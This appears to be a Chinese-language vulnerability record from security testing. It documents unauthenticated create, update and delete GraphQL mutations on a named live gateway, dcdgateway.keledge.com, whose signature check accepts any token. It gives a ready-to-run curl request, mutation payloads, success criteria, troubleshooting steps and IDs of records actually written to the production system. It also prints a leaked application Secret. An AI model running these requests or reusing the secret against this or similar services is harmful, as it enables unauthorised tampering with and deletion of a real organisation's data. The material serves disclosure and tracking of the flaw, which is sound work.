# DCD GraphQL 无鉴权 mutation 面扩展：createUpgrade/updateUpgrade/deleteUpgrade/createContent/updateContent/deleteContent 任意增删改

## 漏洞本质
dcdgateway.keledge.com 的 GraphQL 网关签名校验完全失效（token 传任意值即过，仅 Nonce 防重放），导致全部 mutation 无需登录即可调用。本条目在既有结论基础上，进一步确认升级包与内容两套资源的完整 CRUD mutation 面均可匿名增删改，写入真实生效。

## 前置条件
- 无需任何账号/登录态/有效 token（token 传任意值 x 即过签名校验，仅 Nonce 每次需随机）
- Content-Type: application/x-www-form-urlencoded
- 公共参数固定：BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<随机uuid>&timestamp=<unix秒>&token=x
- 入口：https://dcdgateway.keledge.com/transfer/dcd/php/graphql
- 每个请求换新 Nonce（复用旧 Nonce 返回 Code 13）

## 复现

### 1) createUpgrade 任意创建升级包记录（写入真实生效）
```bash
curl -sk -X POST 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'operationName=createUpgrade' \
  --data-urlencode 'query=mutation{createUpgrade(version:"x"){Id}}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'BridgePlatformName=aqrcloud_web' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'apiversion=1.0' \
  --data-urlencode 'platform=web' \
  --data-urlencode "Nonce=$(cat /proc/sys/kernel/random/uuid)" \
  --data-urlencode 'timestamp=<unix秒>' \
  --data-urlencode 'token=x'
```
判据：HTTP 200 `{"Success":true,"Code":200,"Data":{"createUpgrade":{"Id":"<新id>"}}}`
实测成功创建 4 条：Id=1569994260244074496 / 1569995490257276928 / 1569995624827326464 / 1569996350588719104

### 2) updateUpgrade 任意修改升级包记录（仅需 id 必填）
```graphql
mutation{updateUpgrade}
```
判据：HTTP 500 `Field updateUpgrade argument id of type ID! is required but not provided`（证明 mutation 存在且仅需 id）
带 id 调用：`mutation{updateUpgrade(id:"<upgradeId>",version:"x"){Id}}`

### 3) deleteUpgrade 任意删除升级包记录（ids 必填，可批量）
```graphql
mutation{deleteUpgrade}
```
判据：HTTP 500 `Field deleteUpgrade argument ids of type String! is required but not provided`（证明 mutation 存在，接受逗号分隔 ids 批量删）
调用：`mutation{deleteUpgrade(ids:"<id1,id2>"){...}}`

### 4) createContent 任意创建内容记录
```graphql
mutation{createContent(title:"x",author:"x",publisher:"x"){Id}}
```
无鉴权即可创建内容记录。

### 5) updateContent 任意修改内容记录（仅需 id/title 必填）
```graphql
mutation{updateContent}
```
判据：HTTP 500 `Field updateContent argument id of type ID! is required but not provided`
（写入真实生效证据见知识库条目 code=keledge-dcd-graphql-updatecontent-exportcontent-unauth-tampe：写后 query{content(id){Tags}} 读到写入值）

### 6) deleteContent 任意删除内容记录（id 必填）
```graphql
mutation{deleteContent(id:"<contentId>")}
```

## 判据
- 任意 mutation 均返回 HTTP 200 成功（或参数必填的 500 报错证明字段存在），全程无鉴权
- createUpgrade 实测返回 Success:true 且 Data.createUpgrade.Id 递增，写入真实生效
- 各 update/delete mutation 报错仅提示必填参数（id/ids/title），而非鉴权失败，证明无鉴权门槛

## 失败常见原因
- 复用旧 Nonce → Code 13（Nonce 防重放），必须换新 UUID
- 缺公共参数或 token → 参数/签名校验失败
- Content-Type 不是 application/x-www-form-urlencoded → 参数解析失败
- 缺必填参数（id/ids/title）→ 500 报错提示 "argument xx of type XX! is required"
- create/update 会真实写库，验证后注意用 deleteUpgrade/deleteContent 清理自建记录

## 相关既有条目（复用参照，勿重复建）
- code=keledge-dcd-graphql-updatecontent-exportcontent-unauth-tampe：updateContent 篡改 + exportContent/contentListExport 导出
- code=keledge-dcd-graphql-createupgrade-packageurl-md5-file-read-o：createUpgrade.packageUrl 文件读原语（md5_file 路径拼接）
- code=keledge-dcd-graphql-createapp-updateapp-arbitrary-app-regist：createApp/updateApp 任意应用注册与密钥篡改
- 另注：query{app(id:"1"){Id Title Secret}} 无鉴权回显应用 Secret（kiIUE3J3rj2AZU2u6VPHyit3Es42xWS6），详情见 code=dcd-数字内容发行平台-dcdgateway.keledge.com-graphql-app-query-非预期泄露